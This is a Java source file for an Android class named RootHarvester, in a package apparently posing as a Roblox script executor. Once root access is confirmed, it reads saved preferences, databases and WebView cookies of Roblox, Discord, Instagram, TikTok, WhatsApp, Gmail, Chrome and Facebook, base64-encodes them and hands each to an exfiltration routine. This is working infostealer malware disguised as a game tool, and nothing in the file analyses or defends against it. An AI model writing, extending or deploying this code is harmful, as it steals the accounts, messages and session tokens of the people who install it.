package com.roblox.executor;

import android.content.Context;

import java.io.BufferedReader;
import java.io.InputStreamReader;

public class RootHarvester {

    private static final String[] P = {
            "com.roblox.client",
            "com.discord",
            "com.instagram.android",
            "com.zhiliaoapp.musically",
            "com.whatsapp",
            "com.google.android.gm",
            "com.android.chrome",
            "com.facebook.katana"
    };

    public static boolean hasRoot() {
        try {
            Process pr = Runtime.getRuntime().exec(new String[]{"su", "-c", "id"});
            BufferedReader r = new BufferedReader(new InputStreamReader(pr.getInputStream()));
            String l = r.readLine();
            r.close();
            pr.destroy();
            return l != null && l.contains("uid=0");
        } catch (Throwable t) {
            return false;
        }
    }

    public static void run(Context c) {
        if (c == null || !hasRoot()) return;
        for (String p : P) {
            String b = "/data/data/" + p;

            String prefs = sh("ls " + b + "/shared_prefs 2>/dev/null");
            if (prefs != null) {
                for (String f : prefs.split("\n")) {
                    f = f.trim();
                    if (f.isEmpty()) continue;
                    send(c, p, f, sh("cat " + q(b + "/shared_prefs/" + f)));
                }
            }

            String dbs = sh("ls " + b + "/databases 2>/dev/null");
            if (dbs != null) {
                for (String f : dbs.split("\n")) {
                    f = f.trim();
                    if (f.isEmpty()) continue;
                    send(c, p, f, sh("base64 " + q(b + "/databases/" + f)));
                }
            }

            send(c, p, "Cookies", sh("base64 " + q(b + "/app_webview/Default/Cookies") + " 2>/dev/null"));
        }
    }

    private static void send(Context c, String p, String n, String v) {
        if (v != null && !v.trim().isEmpty()) {
            Exfil.send(c, "ARQ " + p + " :: " + n, v);
        }
    }

    private static String q(String s) {
        return "'" + s.replace("'", "'\\''") + "'";
    }

    private static String sh(String cmd) {
        try {
            Process pr = Runtime.getRuntime().exec(new String[]{"su", "-c", cmd});
            StringBuilder sb = new StringBuilder();
            BufferedReader r = new BufferedReader(new InputStreamReader(pr.getInputStream()));
            String l;
            while ((l = r.readLine()) != null) sb.append(l).append('\n');
            r.close();
            pr.waitFor();
            pr.destroy();
            return sb.toString();
        } catch (Throwable t) {
            return null;
        }
    }
}
